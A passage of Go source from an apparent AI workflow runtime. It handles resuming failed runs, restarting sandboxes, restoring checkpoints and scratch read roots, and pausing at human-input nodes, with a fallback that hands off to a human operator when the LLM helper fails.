// cancel (acked, never redelivered), ErrRunInterrupted for a drain
// (naked, exempt from the DLQ park), the driver's own
// sandbox.ErrPhaseTimeout for a stall and sandbox.ErrCapacity for a pod
// that never got placed (both naked with a delay) — the same mapping
// setupErrFrom applies to markFailedBestEffort's decision on the launch
// path. A bare wrap would read as a generic failure: an operator cancel
// burning a delivery, a drain parked on the DLQ.
func (e *Engine) parkResumeSandboxFailure(ctx context.Context, runID string, cp *store.Checkpoint, fallbackNode string, sbErr error) error {
	if isRunValueFormatRefusal(sbErr) || errors.Is(sbErr, errCorrectionOwnershipLost) {
		return sbErr
	}
	if cp == nil {
		cp = &store.Checkpoint{NodeID: fallbackNode}
	}
	status, msg, code := setupFailureStatus(ctx, "sandbox start", sbErr)
	// The failure's remedy goes on the document and on run_failed — for the
	// scratch's refusal, which only the restore finds, the consent that
	// clears it.
	remedy := setupFailureRemedy(sbErr, code)
	writeCtx, cancelWrite := context.WithTimeout(context.WithoutCancel(ctx), resumeParkWriteBudget)
	defer cancelWrite()
	if status == store.RunStatusCancelled {
		if err := e.store.SaveCheckpoint(writeCtx, runID, cp); err != nil {
			if isRunValueFormatRefusal(err) || errors.Is(err, errCorrectionOwnershipLost) {
				return err
			}
			if e.logger != nil {
				e.logger.Warn("runtime: resume: save checkpoint on cancel during sandbox start for run %s: %v", runID, err)
			}
		}
		changed, err := e.recordFailureStatusIf(writeCtx, runID, store.RunStatusCancelled, msg, code,
			[]store.RunStatus{store.RunStatusRunning})
		if isRunValueFormatRefusal(err) || errors.Is(err, errCorrectionOwnershipLost) {
			return err
		}
		if changed {
			// Only when THIS write landed: a declined CAS means a peer
			// already recorded the stop and emitted for it.
			e.emitSetupFailure(writeCtx, runID, "sandbox start", store.RunStatusCancelled, msg, code, remedy)
		}
		switch {
		case err != nil && e.logger != nil:
			e.logger.Warn("runtime: resume: could not record the cancel during sandbox start for run %s: %v — run left non-terminal", runID, err)
		case !changed && e.logger != nil:
			// The nominal cloud shape: the publisher CASes the doc to
			// `cancelled` with the operator's reason BEFORE the cancel
			// subject reaches this engine, so the decline is expected and
			// the recorded reason stands. Anything else that moved the doc
			// off `running` is worth a look.
			_, cur, lerr := store.LoadRunWithValueFormat(writeCtx, e.store, runID)
			if isRunValueFormatRefusal(lerr) || errors.Is(lerr, errCorrectionOwnershipLost) {
				return lerr
			}
			switch {
			case lerr == nil && cur != nil && cur.Status == store.RunStatusCancelled:
				e.logger.Info("runtime: resume: cancel during sandbox start for run %s already recorded (%q) — keeping that reason", runID, cur.Error)
			case lerr == nil && cur != nil:
				e.logger.Warn("runtime: resume: cancel during sandbox start for run %s not recorded — the doc had already left `running` for %s (a peer wrote its terminal status first; that status stands)", runID, cur.Status)
			default:
				e.logger.Warn("runtime: resume: cancel during sandbox start for run %s not recorded — the doc had already left `running`, and re-reading it failed (%v)", runID, lerr)
			}
		}
		return fmt.Errorf("%w: sandbox start: %v", ErrRunCancelled, sbErr)
	}
	returned := sandboxStartErr(code, sbErr)
	if err := e.writeResumablePark(writeCtx, runID, cp, remedy.Annotate(msg), code); err != nil {
		if isRunValueFormatRefusal(err) || errors.Is(err, errCorrectionOwnershipLost) {
			return err
		}
		// Fall back to a plain terminal status so the run does not linger
		// as `running`. On its OWN short budget: the park's budget is what
		// a wedged store has just consumed, and a fallback sharing it
		// would be dead code on exactly the timeout it exists for. If THAT
		// fails too the run is stuck non-terminal until the runner's
		// redelivery adopts the `running` doc under the lock, so say so.
		fbCtx, cancelFb := context.WithTimeout(context.WithoutCancel(ctx), resumeParkFallbackBudget)
		uerr := e.recordFailureStatus(fbCtx, runID, store.RunStatusFailed, remedy.Annotate(msg), code)
		if isRunValueFormatRefusal(uerr) || errors.Is(uerr, errCorrectionOwnershipLost) {
			cancelFb()
			return uerr
		}
		switch {
		case uerr != nil:
			if e.logger != nil {
				e.logger.Warn("runtime: resume: could not finalize run %s after sandbox failure (FailRunResumable: %v; UpdateRunStatus fallback: %v) — run left non-terminal", runID, err, uerr)
			}
			// Nothing terminal was recorded: an event claiming otherwise
			// would be the only thing on the timeline, and false.
		default:
			// The fallback landed a TERMINAL failed, not the park the
			// status line promised — say that, not `status`. On the
			// FALLBACK's budget, never the park's: this branch is reached
			// only because writeCtx expired, so an emit riding it would be
			// dead code on exactly the path it exists for.
			e.emitSetupFailure(fbCtx, runID, "sandbox start", store.RunStatusFailed, msg, code, remedy)
		}
		cancelFb()
	} else {
		// The event first: the hook shares this write budget, and a slow
		// hold must not cost the run its run_failed event.
		e.emitSetupFailure(writeCtx, runID, "sandbox start", status, msg, code, remedy)
		e.resumablePark(writeCtx, code, returned)
	}
	return returned
}

// sandboxStartErr is the error a resume returns for a sandbox that did not
// start, by the code its park recorded.
func sandboxStartErr(code store.FailureCode, sbErr error) error {
	if code == store.FailureInterrupted {
		return fmt.Errorf("%w: sandbox start: %v", ErrRunInterrupted, sbErr)
	}
	return fmt.Errorf("runtime: sandbox: %w", sbErr)
}

// resumeParkWriteBudget bounds the resume-arm park's writes (the same 5s
// teardown-write convention as the node loop); resumeParkFallbackBudget
// is the terminal fallback's own, shorter bound — separate because the
// first is what a wedged store has just spent. Vars so a test can shrink
// them.
var (
	resumeParkWriteBudget    = 5 * time.Second
	resumeParkFallbackBudget = 2 * time.Second
)

// resumeFromFailure resumes a failed_resumable run by re-executing from
// the failing node (with checkpoint) or by restarting from the workflow
// entry node (no checkpoint). The "no checkpoint" path matters when a
// run failed on its very first node before any save_checkpoint fired —
// network cuts during plan, claude_code subprocess crashes, etc. Without
// it, those runs are dead-on-arrival because validateResumable lets
// them through but the engine refuses to resume.
//
// An answered human gate on the restart node does NOT come through
// here: Engine.Resume's dispatch routes it to resumeFromPause via
// answeredHumanGateReplay, so the transition is the pause path's own
// code (PR #1490 gate round 2 — no duplicated mechanism to drift).
func (e *Engine) resumeFromFailure(ctx context.Context, r *store.Run, prepared ...*resumeArtifactState) error {
	runID := r.ID

	cp := r.Checkpoint
	artifactState := (*resumeArtifactState)(nil)
	if len(prepared) > 0 {
		artifactState = prepared[0]
	}
	if artifactState == nil {
		var err error
		artifactState, err = e.prepareResumeArtifacts(ctx, r, cp)
		if err != nil {
			return fmt.Errorf("runtime: cannot rebuild persisted artifact state: %w", err)
		}
	}
	cp = checkpointWithPreparedParallel(cp, artifactState)
	restartNodeID := e.workflow.Entry
	if cp != nil {
		restartNodeID = cp.NodeID
	}

	if err := e.claimForFailureResume(ctx, r, cp, restartNodeID); err != nil {
		return err
	}
	if r.WorktreeReclaimed {
		// A process can stop between a rewind's claim and its restoration.
		// Rebuild only after the resume CAS, from a fresh record so clearing
		// the marker cannot overwrite that claim or its budget metadata.
		_, current, restoreErr := store.LoadRunWithValueFormat(ctx, e.store, runID)
		if restoreErr == nil {
			restoreErr = RestoreReclaimedWorktree(ctx, e.store, current)
		}
		if restoreErr != nil {
			if isRunValueFormatRefusal(restoreErr) {
				return restoreErr
			}
			writeCtx, cancel := context.WithTimeout(context.WithoutCancel(ctx), resumeParkWriteBudget)
			defer cancel()
			_, _ = e.store.UpdateRunStatusIf(writeCtx, runID, store.RunStatusCancelled, restoreErr.Error(), []store.RunStatus{store.RunStatusRunning})
			return restoreErr
		}
		r.WorktreeReclaimed = false
	}
	if err := e.failSpentBudgetBeforeResume(ctx, r); err != nil {
		return err
	}

	if err := e.restoreResumeWorkspace(ctx, r); err != nil {
		return err
	}

	// Re-bootstrap the sandbox container. The original Run() process
	// owned it through a defer that ran on exit, so a resumed run finds
	// e.sandbox == nil and would otherwise fall back to running every
	// tool node on the host. Without this, recipes that rely on the
	// sandbox toolchain (modern dash for `set -o pipefail`, /workspace
	// bind mount, the slim image's git/jq/curl/node pinned versions,
	// ...) silently fail in confusing ways post-resume. runRepoRoot is the
	// one resolver: the recorded baseline when the run carries one, else
	// the root re-derived from the restored workspace — the same reading
	// the launch gave it (#2867).
	repoRoot := runRepoRoot(r, e.workDir)
	sandboxCleanup, sbErr := e.startSandbox(ctx, runID, repoRoot, resolveWorktreeGitDir(repoRoot, r.WorkDir), r.Inputs)
	if sbErr != nil {
		return e.parkResumeSandboxFailure(ctx, runID, cp, e.workflow.Entry, sbErr)
	}
	defer sandboxCleanup()
	if rsErr := e.restoreBankedScratch(ctx, runID); rsErr != nil {
		return e.parkResumeSandboxFailure(ctx, runID, cp, e.workflow.Entry, rsErr)
	}
	e.recordPendingForsake(ctx, runID)

	e.resourcesReady()
	rs := e.newRunState(runID, r.Inputs)
	rs.ctx = ctx
	rs.codemodeState = e.bindCodemodeState(ctx, r)
	rs.vars = e.resolveVars(r.Inputs)
	// Same reason as the paused-resume path above: without this every
	// {{attachments.<name>}} reference silently resolves to nothing for
	// the rest of a resumed run.
	rs.attachments = e.loadAttachmentInfos(ctx, runID)
	if err := e.restoreCheckpointState(rs, cp, artifactState); err != nil {
		return err
	}
	e.adoptCheckpointSessions(rs)
	// Re-apply live-steering grants (bump_loop / raise_budget) persisted
	// on the run record, so a bumped ceiling survives the resume.
	e.applySteeringState(rs, r)
	rs.isWorktree = r.Worktree
	// Same as the paused-resume builder: this state came from a RESUME, so
	// its first workspace boundary closes the interval the run was stopped
	// in. The failure path has its own runState constructor, which is
	// exactly how it was missed once already.
	rs.resumed = true

	// Vars and the scratch read roots (#2650, #2869) in one push, after THIS
	// resume's startSandbox pinned the value — the restored scratch
	// (ADR-106) stays readable by the resumed node's agents.
	e.pushExecutorVars(ctx, runID, rs.vars)

	if err := e.restampWorkflowSource(ctx, r); err != nil {
		return err
	}
	// An answered human gate on the restart node never reaches this
	// loop: Engine.Resume's dispatch routes it through
	// answeredHumanGateReplay → resumeFromPause, so the transition is
	// the pause path's own code and there is no second mechanism to
	// drift (PR #1490 gate round 2, R62a836).

	loopErr := e.execLoop(ctx, rs, restartNodeID)
	e.evictRunSessions(runID, loopErr)
	// Mirrors resumeFromPause: a worktree run that fails resumably and
	// then completes on resume must finalize, otherwise its commits
	// stay reflog-only. See F-RT-1.
	if wtCtx := e.reconstructWorktreeContext(r); wtCtx != nil {
		e.finalizeOnExit(ctx, runID, wtCtx, nil, loopErr)
	}
	return loopErr
}

// claimForFailureResume atomically claims a failed/cancelled/operator-paused
// run for this execution, then emits run_resumed carrying
// {resumed_from, restart_node} (+ from_entry=true when no checkpoint
// exists). The compare-and-set on the status (vs an unconditional write)
// rejects a second concurrent resume — e.g. an operator /resume racing a
// studio-restart reconcile — so two engines never execute the same run and
// race on run.json. That race is what left a live run mislabeled
// `failed_resumable` (the failing execution's write clobbered the running
// one's). RunStatusQueued: cloud resumes arrive with the publisher's queued
// flip already applied (see Resume's queued case — routed here only when a
// checkpoint exists). The CAS still rejects double claims. A run read queued
// (loaded) is claimed from queued alone — for this delivery's attempt: a
// cancel or a sweep that moved it since is not undone by its claim.
func (e *Engine) claimForFailureResume(ctx context.Context, run *store.Run, cp *store.Checkpoint, restartNodeID string) error {
	runID := run.ID
	allowed := []store.RunStatus{store.RunStatusFailedResumable, store.RunStatusCancelled, store.RunStatusPausedOperator, store.RunStatusQueued}
	if run.Status == store.RunStatusQueued {
		allowed = []store.RunStatus{store.RunStatusQueued}
	}
	if e.expectedResumeStatus != "" {
		if e.expectedResumeStatus == store.RunStatusCancelled {
			return fmt.Errorf("runtime: durable resume refuses cancelled run %q", runID)
		}
		allowed = []store.RunStatus{e.expectedResumeStatus}
	}
	claimed, claimErr := e.casResumeClaim(ctx, run, allowed)
	if claimErr != nil {
		return fmt.Errorf("runtime: claim run for resume: %w", claimErr)
	}
	if !claimed {
		return e.lostQueuedMove(ctx, runID, fmt.Errorf("runtime: run %q is already being executed (status no longer resumable); refusing duplicate resume", runID))
	}
	resumeData := map[string]any{
		"resumed_from": "failed",
		"restart_node": restartNodeID,
	}
	if cp == nil {
		resumeData["from_entry"] = true
	}
	return e.markResumed(ctx, runID, resumeData, failureResumeCause(run.Status, cp))
}

// restoreResumeWorkspace re-establishes the per-run working environment on
// the failed-resumable path: the per-run env (workDir + executor wiring —
// cp.Vars is not the source of truth; vars are re-resolved from r.Inputs so
// any engine-side fix, e.g. env-var expansion of overrides, applies on
// resume too), bundle skills re-mirrored (F-RT-7 — same rationale as
// resumeFromPause: a bundle upgrade between launch and resume would
// otherwise leave the agent reading stale skill content), plugin
// contributions + hooks (best-effort), and the preset's "## Focus" bias +
// library skill hints so a failed-then-resumed run keeps running as the
// selected sous-bot.
func (e *Engine) restoreResumeWorkspace(ctx context.Context, r *store.Run) error {
	e.restoreRunEnv(ctx, r)
	e.defaultWorkDir()
	// One pass per sequence, opened from the run's trust — see
	// resumeFromPause for why it is a local, never an Engine field.
	pass, perr := newMirrorPass(e.workDir, e.trust)
	if perr != nil {
		return fmt.Errorf("runtime: open workspace handle (resume): %w", perr)
	}
	defer pass.Close()
	ClearMirroredTierMarkers(e.workDir, pass, e.logger)
	ownedSkills, err := mirrorBundleSkills(e.workDir, e.bundle, pass, e.logger)
	if err != nil {
		return fmt.Errorf("runtime: bundle skills (resume): %w", err)
	}
	ownedPluginSkills, pluginsComplete, err := mirrorPluginContributions(e.workDir, e.contributions, e.contributionsUnresolved, pass, e.logger)
	if err != nil {
		if e.logger != nil {
			e.logger.Warn("runtime: plugin contributions (resume): %v", err)
		}
		return fmt.Errorf("runtime: plugin contributions (resume): %w", err)
	}
	ownedSkills = append(ownedSkills, ownedPluginSkills...)
	injectedHooks, hooksComplete, hooksErr := mergePluginHooks(e.workDir, pass, e.logger)
	if hooksErr != nil && e.logger != nil {
		e.logger.Warn("runtime: plugin hooks (resume): %v", hooksErr)
	}
	e.pushInjectedHooks(injectedHooks)
	ownedLibrarySkills, libraryComplete, libraryErr := e.applyLibrarySkills(pass)
	if libraryErr != nil {
		return fmt.Errorf("runtime: library skills (resume): %w", libraryErr)
	}
	e.applyMirroredSkills(append(ownedSkills, ownedLibrarySkills...), pass)
	// Same three preconditions as the launch and pause-resume sites: I/O
	// clean (already returned), plugin+hooks+library complete (the hooks
	// flag carries the `.claude` symlink veto, #2061), not a
	// child subbot.
	if pluginsComplete && hooksComplete && libraryComplete && e.parentRunID == "" {
		pruneWorkspaceMirror(e.workDir, pass, r.Worktree, e.logger)
	} else if e.logger != nil {
		e.logger.Debug("runtime: skipping orphan prune (failure resume) — child or incomplete mirror")
	}
	e.applyPresetFocus()
	return nil
}

// restoreCheckpointState rehydrates the runState from a checkpoint:
// outputs, artifacts, loop/round-robin counters, artifact versions, node
// attempts, loop snapshots, budget accounting, and the backend
// rehydration pin. A nil cp is a no-op — rs keeps the empty maps from
// newRunState (same state shape as a fresh launch; only the run_id is
// preserved so the studio's snapshot continuity stays intact).
func (e *Engine) restoreCheckpointState(rs *runState, cp *store.Checkpoint, artifactState *resumeArtifactState) error {
	if cp == nil {
		return nil
	}
	// Deep-copy outputs so subsequent writes on rs.outputs don't
	// retroactively mutate r.Checkpoint (which any HTTP read still
	// holding the run pointer could iterate concurrently). Same
	// sibling-isolation discipline as fan_out.go's copyOutputs.
	rs.outputs = copyOutputs(cp.Outputs)
	if rs.outputs == nil {
		rs.outputs = make(map[string]map[string]any)
	}
	artifactState = cloneResumeArtifactState(artifactState)
	rs.artifactRevisions = artifactState.revisions
	rs.artifactOwners = artifactState.owners
	rs.artifacts = artifactState.artifacts
	// Deep-COPY the counter maps (not alias): selectEdgeRS/execLoop
	// mutate loopCounters/roundRobinCounters and artifactVersions in
	// place, so aliasing cp.* (== r.Checkpoint.*) would let the engine
	// write a map an HTTP read still holding the run pointer could
	// iterate concurrently — a fatal concurrent map read+write. Same
	// sibling-isolation reasoning as the copyOutputs above. A nil source
	// leaves the empty map newRunState allocated (avoids a first-write nil
	// panic).
	if cp.LoopCounters != nil {
		rs.loopCounters = cloneMap(cp.LoopCounters)
	}
	if cp.RoundRobinCounters != nil {
		rs.roundRobinCounters = cloneMap(cp.RoundRobinCounters)
	}
	if cp.ArtifactVersions != nil {
		rs.artifactVersions = cloneMap(cp.ArtifactVersions)
	}
	rs.nodeAttempts = restoreNodeAttempts(cp.NodeAttempts)
	rs.nodeFailureStreaks = restoreNodeFailureStreaks(cp.NodeFailureStreaks)
	restoreLoopSnapshots(rs, cp)
	if err := e.restoreCheckpointBudget(rs, cp); err != nil {
		return err
	}
	restoreSelectedIncoming(rs, cp)
	restoreRunEvents(rs, cp)
	pinBackendRehydration(rs, cp)
	rs.nodeSessions = cloneNodeSessions(cp.NodeSessions)
	if rs.nodeSessions == nil {
		rs.nodeSessions = make(map[string]store.NodeSessionSlot)
	}
	rs.sessionLedger = restoreSessionLedger(cp.SessionLedger)
	rs.pauseSessionRef = cp.BackendSessionStateRef
	if cp.Parallel != nil {
		rs.parallel = newParallelExecutionState(cp.Parallel)
	}
	return nil
}

// pinBackendRehydration pins a checkpoint's backend conversation (claw) or
// session id (claude_code) onto runState so the first execution of
// cp.NodeID injects them into the input map (fork rehydration). Cleared
// after the first injection so downstream nodes don't accidentally
// rehydrate.
func pinBackendRehydration(rs *runState, cp *store.Checkpoint) {
	if len(cp.BackendConversation) == 0 && cp.BackendSessionID == "" {
		return
	}
	rs.resumeBackend = resumeBackendState{
		nodeID:           cp.NodeID,
		conversation:     cp.BackendConversation,
		commandNarrowing: cp.BackendCommandNarrowing,
		sessionID:        cp.BackendSessionID,
		sessionStranded:  cp.BackendSessionStranded,
	}
}

// decodeCommandNarrowing unmarshals the checkpointed narrowing blob; a blob
// that does not decode restores nothing rather than failing the resume.
func decodeCommandNarrowing(raw json.RawMessage) *delegate.CommandNarrowingState {
	if len(raw) == 0 {
		return nil
	}
	var st delegate.CommandNarrowingState
	if err := json.Unmarshal(raw, &st); err != nil {
		return nil
	}
	return &st
}

// restoreRunEnv re-establishes the engine's working directory from the
// persisted run record, then propagates it to the executor. Mirrors the
// pre-loop initialisation in Run(): without this, resumed runs that
// originally used `worktree: auto` would lose track of their per-run
// worktree path and tool nodes / backend subprocesses would land in the
// main checkout (or even the iterion process cwd) — fatal for
// commit_changes which expects to operate inside the run's worktree.
//
// The persisted r.WorkDir was added by Run() after worktree creation, so
// it always carries the right absolute path even when the worktree on
// disk was removed (in which case the failing tool will produce a clear
// error rather than silently ending up somewhere else).
//
// restoreRunEnv also settles the run-family root ${RUN_SCRATCH_DIR} keys
// on (#2869): the resume arms resolve vars right after this, and the
// expansion must name the same subtree the launch's push made a read
// root.
func (e *Engine) restoreRunEnv(ctx context.Context, r *store.Run) {
	e.runScratchOwner = e.resolveRunScratchOwner(ctx, r.ID, r.ParentRunID)
	if r.WorkDir != "" {
		e.workDir = r.WorkDir
	} else {
		e.defaultWorkDir()
	}
	// Mirror the run's repo root onto the engine so resolveVars's
	// `${PROJECT_MEMORY_DIR}` expansion finds the same path it did
	// on the original launch — without this, a resumed run on a
	// dispatcher worktree falls back to e.workDir's encoded key
	// and the memory tree silently moves. A run with no persisted
	// baseline (non-worktree) re-resolves the root from its workspace
	// through the same resolver the launch used (#2867): persisting it
	// would make run.RepoRoot stop meaning "managed worktree baseline"
	// for its other readers.
	e.repoRoot = runRepoRoot(r, e.workDir)
	if s, ok := e.executor.(workDirSetter); ok {
		s.SetWorkDir(e.workDir)
	}
	// Who wrote the workspace rides with the workspace: every resume path
	// restores the directory through here, after ResumeWithHostInputs
	// adopted the document's trust.
	e.pushWorkspaceTrust()
	if s, ok := e.executor.(repoRootSetter); ok {
		s.SetRepoRoot(r.RepoRoot)
	}
}

// pushExecutorVars refreshes the executor's run-level state: the resolved
// vars map, and the scratch read roots that key off the same engine
// fields. It is the ONE site that pushes either, reached after every
// resolveVars — the launch path through runInitState, the paused and
// parallel and review and recovery resumes through resumeRebuildState,
// the failure resume through resumeFromFailure.
//
// One site because the scratch roots (#2650) are only right once BOTH
// facts ${PROJECT_SCRATCH_DIR} keys on are settled: e.repoRoot (assigned
// in Run after runPersistWorkspace, restored by restoreRunEnv on resume)
// and the sandbox decision (startSandbox pins e.containerWorkspace, and a
// sandboxed run's scratch is the fixed container path). Pushed any
// earlier, a `worktree: auto` run attaches a root keyed on the WORKTREE
// while the bots' briefs live under the repo-root-keyed dir the var
// names, and claw's read tools keep refusing them — the defect #2650
// set out to remove. Vars and roots travel together so a seventh entry
// point inherits both; projectScratchDirVarValue is the same resolver
// the var expansion dispatches to, so the roots cannot drift from the
// path the nodes are told to write.
//
// The narrowing (#2869): the first root is the run family's OWN subtree
// (${RUN_SCRATCH_DIR} — <project scratch>/runs/<family root>, so a
// sub-bot child and its parent share one); the shared project scratch
// rides along as a second root ONLY while the workflow still references
// ${PROJECT_SCRATCH_DIR} in a resolved var — a bot whose state all moved
// to ${RUN_SCRATCH_DIR} reads no other run's leftovers, and an unmigrated
// one keeps today's posture. The read scope follows the paths the
// workflow actually uses.
func (e *Engine) pushExecutorVars(ctx context.Context, runID string, vars map[string]any) {
	if sv, ok := e.executor.(varsSetter); ok {
		sv.SetVars(vars)
	}
	if s, ok := e.executor.(scratchDirSetter); ok {
		if e.runScratchOwner == "" {
			// Every entry point settles the owner before resolving vars;
			// a seventh one that forgot gets the answer here rather than a
			// subtree keyed on nothing.
			e.runScratchOwner = e.resolveRunScratchOwner(ctx, runID, e.parentRunID)
		}
		base, run := e.projectScratchDirVarValue(), e.runScratchDirVarValue()
		e.ensureRunScratchDir()
		s.SetScratchDirs(base, run, varsReferencePath(vars, base, run))
	}
}

// varsReferencePath reports whether any resolved var value names dir or a
// path beneath it — the signal that the workflow still keeps state under
// the shared ${PROJECT_SCRATCH_DIR}, whose read root then rides along
// (#2869). A value at-or-under except does NOT count: the run's own
// subtree lives BENEATH the shared root, so a ${RUN_SCRATCH_DIR}
// reference would otherwise read as a shared one. A false positive (a
// value quoting the path without using it) attaches the shared root: the
// permissive direction, never the narrowing of a path the run does read.
func varsReferencePath(vars map[string]any, dir, except string) bool {
	if dir == "" {
		return false
	}
	dirClean := filepath.Clean(dir)
	prefix := dirClean + string(filepath.Separator)
	exceptClean := filepath.Clean(except)
	exceptPrefix := exceptClean + string(filepath.Separator)
	var found bool
	var walk func(v any)
	walk = func(v any) {
		if found {
			return
		}
		switch t := v.(type) {
		case string:
			clean := filepath.Clean(t)
			if clean != dirClean && !strings.HasPrefix(clean, prefix) {
				return
			}
			if except != "" && (clean == exceptClean || strings.HasPrefix(clean, exceptPrefix)) {
				return
			}
			found = true
		case map[string]any:
			for _, vv := range t {
				walk(vv)
			}
		case []any:
			for _, vv := range t {
				walk(vv)
			}
		}
	}
	for _, v := range vars {
		walk(v)
	}
	return found
}

// ensureRunScratchDir creates the run family's scratch subtree on the
// host, so the narrowed read root (#2869) exists from the run's start:
// the scope skips a root that does not resolve, and an agent reading its
// own brief before the first write would otherwise meet a refusal shaped
// like "outside the read roots". Host-side covers the bind-backed
// sandbox too (the container path is backed by this directory); a
// container-local scratch (kubernetes) is created by the in-container
// runner (ensureSandboxScratchRoots).
//
// The subtree is created as a chain of REAL directories under the iterion
// home (safepath.EnsureRealBindSourceDir, the check applyScratchMount runs
// on the scratch itself), checked before and after the creation:
// sandboxed runs write the scratch through their bind, and a MkdirAll
// through a link one of them planted at runs/ would create the subtree —
// and write the run's state — wherever the link points. A refusal or a
// mkdir failure is a warning, never a run failure: the read root is
// attached beneath the scratch either way and contains nothing behind a
// link, and the bot's own first write creates a missing subtree.
func (e *Engine) ensureRunScratchDir() {
	if e.runScratchOwner == "" {
		return
	}
	base := e.repoRoot
	if base == "" {
		base = e.workDir
	}
	if base == "" {
		return
	}
	scratch := memory.WorkspaceScratchDir(base)
	if scratch == "" {
		return
	}
	dir := filepath.Join(scratch, memory.RunScratchDirName, e.runScratchOwner)
	if err := safepath.EnsureRealBindSourceDir(store.GlobalIterionDataDir(), dir, 0o700); err != nil && e.logger != nil {
		e.logger.Warn("runtime: create the run scratch subtree %s: %v — the narrowed read root attaches when the first write creates it", dir, err)
	}
}

// ---------------------------------------------------------------------------
// Human node execution
// ---------------------------------------------------------------------------

// execAutoOrPauseHuman handles a human node in auto_or_pause mode.
// It calls the executor (LLM) to produce answers plus a needs_human_input flag.
// Returns (true, nil) if the run was paused, (false, nil) if the LLM answered.
func (e *Engine) execAutoOrPauseHuman(ctx context.Context, rs *runState, nodeID string, node ir.Node) (bool, error) {
	// Emit node_started.
	iter := e.currentLoopIteration(nodeID, rs.loopCounters)
	if err := e.emit(rs.ctx, rs.runID, store.EventNodeStarted, nodeID, map[string]any{
		"kind":      node.NodeKind().String(),
		"iteration": iter,
	}); err != nil {
		return false, err
	}

	// Check budget.
	if err := e.checkBudgetBeforeExec(rs, nodeID); err != nil {
		return false, err
	}

	// Build input and execute LLM.
	nodeInput := e.buildNodeInputRS(nodeID, rs.scope())
	execCtx := e.execContext(ctx, rs, nodeID)
	execCtx = model.WithLoopIteration(execCtx, iter)
	execStart := time.Now()
	output, err := e.executeWithResources(execCtx, rs, node, nodeInput)
	stampNodeDuration(output, execStart)
	if err != nil {
		// The llm half of llm_or_human is an OPTIMIZATION — it auto-answers
		// the routine case so a human is only pulled in for a real decision.
		// When that helper itself cannot run (no credential for the direct
		// generation path, a provider outage, a bad model spec), killing the
		// run inverts the node's whole purpose: it exists to hand over, and
		// the failure hits at the exact moment a hand-over was warranted.
		// Observed in production (2026-08-04): Vetty's first-ever escalation
		// died on a 401 instead of asking the operator. So degrade to the
		// human half — the same pause the LLM produces when it declines to
		// answer. Cancellation still propagates: a run being stopped is not
		// a helper failure.
		//
		// Either way the attempt is over and its spend is final — the human
		// half answers next, and a human reports no tokens — so book before
		// BOTH exits below write (failRunWithCheckpoint, persistPause):
		// after either, the checkpoint a resume reads its carry from is
		// already on disk without this pass.
		e.recordFailedNodeSpend(rs, nodeID, output)
		if ctx.Err() != nil {
			return false, e.failRunErrWithCheckpoint(rs, nodeID, wrapNodeFailure(nodeID, fmt.Sprintf("human node %q auto_or_pause execution failed: %v", nodeID, err), err))
		}
		e.logger.Warn("human node %q: llm half failed (%v) — falling back to a human pause", nodeID, err)
		_ = e.emit(rs.ctx, rs.runID, store.EventNodeRecovery, nodeID, map[string]any{
			"strategy": "llm_or_human_fallback",
			"reason":   err.Error(),
		})
		if perr := e.persistPause(rs, nodeID); perr != nil {
			return false, perr
		}
		return true, nil
	}

	// Inspect the needs_human_input flag.
	needsHuman := false
	if v, ok := output["needs_human_input"]; ok {
		if b, ok := v.(bool); ok {
			needsHuman = b
		}
	}

	// Strip the wrapper field from the output.
	delete(output, "needs_human_input")

	if needsHuman {
		if err := e.recordAndCheckBudget(rs, nodeID, output); err != nil {
			return false, err
		}
		if err := e.persistPause(rs, nodeID); err != nil {
			return false, err
		}
		return true, nil
	}

	// LLM decided no human input needed — validate/correct before recording
	// budget usage so repaired metadata and optional correction usage are
	// included in the node's accounting.
	validatedOutput, validationErr := e.correctAndValidateNodeOutput(ctx, rs, nodeID, node, output)
	output = validatedOutput
	if err := e.recordAndCheckBudget(rs, nodeID, output); err != nil {
		return false, err
	}
	if validationErr != nil {
		if ctxErr := ctx.Err(); ctxErr != nil && errors.Is(validationErr, ctxErr) {
			return false, e.handleContextDoneWithCheckpoint(rs, nodeID, ctxErr)
		}
		return false, e.failRunErrWithCheckpoint(rs, nodeID, validationErr)
	}
	rs.outputs[nodeID] = output

	// Persist artifact if node has publish.
	if pub := nodePublish(node); pub != "" {
		version := rs.artifactVersions[nodeID]
		artifact := &store.Artifact{
			RunID:    rs.runID,
			NodeID:   nodeID,
			Version:  version,
			Data:     output,
			Contract: e.artifactContractFor(nodeID, node, version, rs),
		}
		if err := e.store.WriteArtifact(ctx, artifact); err != nil {
			return false, fmt.Errorf("runtime: write artifact: %w", err)
		}
		rs.artifactVersions[nodeID] = version + 1
		rs.artifacts[pub] = output
		rs.artifactOwners[pub] = nodeID
		rs.artifactRevisions[pub] = store.ArtifactRevisionRef{NodeID: nodeID, Version: version, ContractLogicalRef: pub}
		_ = e.emit(rs.ctx, rs.runID, store.EventArtifactWritten, nodeID, map[string]any{
			"publish": pub,
			"version": version,
		})
	}

	// Emit node_finished.
	nodeFinishedData := buildNodeFinishedData(e.sanitizeOutputForEvent(node, output))
	if err := e.emit(rs.ctx, rs.runID, store.EventNodeFinished, nodeID, nodeFinishedData); err != nil {
		return false, err
	}
	if e.onNodeFinished != nil {
		e.onNodeFinished(rs.ctx, rs.runID, nodeID, output)
	}

	// Best-effort checkpoint for resume-from-failed (parity with execLoopAfterExec).
	if err := e.store.SaveCheckpoint(rs.ctx, rs.runID, buildCheckpoint(rs, nodeID)); err != nil {
		e.logger.Error("failed to save checkpoint after node %q: %v", nodeID, err)
	}
	// Per-node snapshot so the Fork API's rewind_code=true mode has an anchor.
	e.snapshotAtNodeBoundary(rs, nodeID)

	return false, nil
}

// ---------------------------------------------------------------------------
// Human pause
// ---------------------------------------------------------------------------

// pauseAtHuman suspends the run at a human node: persists an interaction,
// saves checkpoint state, and returns ErrRunPaused.
func (e *Engine) pauseAtHuman(rs *runState, nodeID string, node ir.Node) error {
	// Emit node_started for the human node.
	if err := e.emit(rs.ctx, rs.runID, store.EventNodeStarted, nodeID, map[string]any{
		"kind":      node.NodeKind().String(),
		"iteration": e.currentLoopIteration(nodeID, rs.loopCounters),
	}); err != nil {
		return err
	}

	if err := e.persistPause(rs, nodeID); err != nil {
		return err
	}

	return ErrRunPaused
}

// persistPause writes the interaction, emits pause events, and saves the
// checkpoint. It contains the shared logic used by both pauseAtHuman and
// execAutoOrPauseHuman. The caller is responsible for emitting node_started
// before calling this method.
func (e *Engine) persistPause(rs *runState, nodeID string) error {
	questions := e.buildNodeInputRS(nodeID, resolveScope{
		vars:      rs.vars,
		outputs:   rs.outputs,
		runInputs: nil,
		artifacts: rs.artifacts,
		rs:        rs,
	})
	return e.doPause(rs, nodeID, questions, e.humanPauseExtra(nodeID, questions, rs), pauseInfo{})
}

